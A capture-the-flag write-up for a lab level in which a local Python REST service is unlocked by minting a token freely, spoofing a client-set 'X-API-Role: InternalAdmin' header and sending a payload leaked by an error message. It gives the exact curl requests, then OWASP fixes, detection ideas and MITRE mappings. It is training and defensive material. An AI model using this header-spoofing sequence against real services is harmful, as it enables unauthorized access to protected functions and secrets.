# Linux Intermediate — Level 34: Microservice REST API Handshake

- **Platform:** RedTeamXperience (CICSA V4.INE LITE course)
- **Module:** Part 1: Threats and Vulnerability Management
- **Difficulty / Points:** Medium / 150 pts
- **Date solved:** 2026-12-05
- **Flag:** `CTF{REDACTED}` (flag redacted; copy from the terminal, watch look-alike chars)

## Objective
An internal microservice (Python `BaseHTTP`) listens on `127.0.0.1:8088`. Probe its REST API, complete a multi-step authentication handshake to obtain a session token, then send an authenticated request (token + role header + JSON payload) to `/api/v1/vault/unlock` to retrieve the master key.

## Key concepts
- **REST API:** a service addressed via HTTP URLs (**endpoints**) that returns **JSON**. Driven from the shell with **`curl`**.
- **`127.0.0.1:8088`:** loopback-only service — reachable only from inside the host (same idea as Level 21/22's local services).
- **Headers vs body:** headers carry metadata (`-H "Name: value"`); the body carries the submitted data (`-d 'json'`, with `-H "Content-Type: application/json"`).
- **Multi-step handshake:** one endpoint issues a token; a second endpoint requires that token **plus** extra conditions.
- **The real weakness (OWASP API):** the `X-API-Role: InternalAdmin` header is **client-supplied** — the client declares its own privilege level (Broken Function-Level Authorization), and the server even **leaks the required payload in its error message**.

## Trail
```
cat README ──▶ microservice on 127.0.0.1:8088; satisfy auth; retrieve vaulted master key
   │
curl -s http://127.0.0.1:8088/ ──▶ endpoints:
        POST /api/v1/auth/token      (get a session)
        POST /api/v1/vault/unlock    (needs X-Session-Token + X-API-Role: InternalAdmin)
   │
POST /api/v1/auth/token ──▶ {"status":"ok","token":"d783...","valid_seconds":3600}
   │
POST /vault/unlock + both headers ──▶ 403 error that LEAKS the 3rd requirement:
        "...and payload {'module': 'core_secrets'}"
   │   (wrong turns: shell quoting — a -H "..." missing its closing quote hung on `>`;
   │    and pasting a copied annotation arrow ran as a command)
   │
POST /vault/unlock + headers + -d '{"module":"core_secrets"}' ──▶
        {"status":"success","flag":"CTF{REDACTED}"} 🎯
```

## Commands and their purpose

| # | Command | Purpose |
|---|---|---|
| 1 | `cat README.txt` | Recon — service location + goal |
| 2 | `curl -s http://127.0.0.1:8088/` | Probe the API root → lists the two endpoints and their requirements |
| 3 | `curl -s -X POST http://127.0.0.1:8088/api/v1/auth/token` | Step 1 of the handshake → returns the session `token` |
| 4 | `curl -s -X POST .../vault/unlock -H "X-Session-Token: <tok>" -H "X-API-Role: InternalAdmin"` | First unlock attempt → 403 that **reveals** the required JSON payload |
| 5 | add `-H "Content-Type: application/json" -d '{"module":"core_secrets"}'` | Step 2 complete → vault returns the flag |

## The winning request
```bash
# 1) get a token
curl -s -X POST http://127.0.0.1:8088/api/v1/auth/token
#    -> {"status":"ok","token":"d78320336037973f","valid_seconds":3600}

# 2) unlock with token + role + JSON payload
curl -s -X POST http://127.0.0.1:8088/api/v1/vault/unlock \
  -H "X-Session-Token: d78320336037973f" \
  -H "X-API-Role: InternalAdmin" \
  -H "Content-Type: application/json" \
  -d '{"module": "core_secrets"}'
#    -> {"status":"success","flag":"CTF{REDACTED}"}
```

## Evidence
![API root lists endpoints + token issued](screenshots/linux-intermediate-level-34-api-map.png)
![Authenticated unlock returns the flag](screenshots/linux-intermediate-level-34-flag.png)

## Mistakes made (and lessons)
- **Shell quoting:** a `-H "X-Session-Token: ..."` was missing its **closing quote**, so the shell treated the rest of the line as one unterminated string and dropped to the `>` continuation prompt. Each `-H "..."` must be fully quoted. (Ctrl+C to escape a hung `>`.)
- **Pasted an annotation into the terminal** (a `↑` arrow from notes) → `command not found`. Only paste actual commands.
- **Read the error message** — the 403 literally told us the missing `{'module': 'core_secrets'}` payload. APIs often leak their own requirements in errors.

## Takeaways
- **Why it works:** the "authentication" is theatre. Anyone can mint a token at `/auth/token`, the privileged role is just a header the *client* sets (`X-API-Role: InternalAdmin`), and the server discloses the exact payload needed. No real identity or authorization check happens.
- **Security angle (blue/AppSec):**
  - **OWASP API Security Top 10:** API2 **Broken Authentication** (tokens handed out with no identity proof) and API5 **Broken Function-Level Authorization** (privilege decided by a client-controlled header). Fix: server-side role derivation from an authenticated identity, signed/scoped tokens, and generic error messages that don't leak required parameters.
  - **Detection:** internal services on loopback are still reachable by any local user or a foothold process — monitor for unexpected local HTTP clients (`curl`/`python`) hitting admin endpoints, 401/403 spikes followed by a 200, and token-mint calls from non-service accounts.
  - MITRE: **T1190** (Exploit Public-Facing Application — applied to an internal API) with elements of **T1552** (Unsecured Credentials: the vaulted key) and **T1528** (Steal Application Access Token).
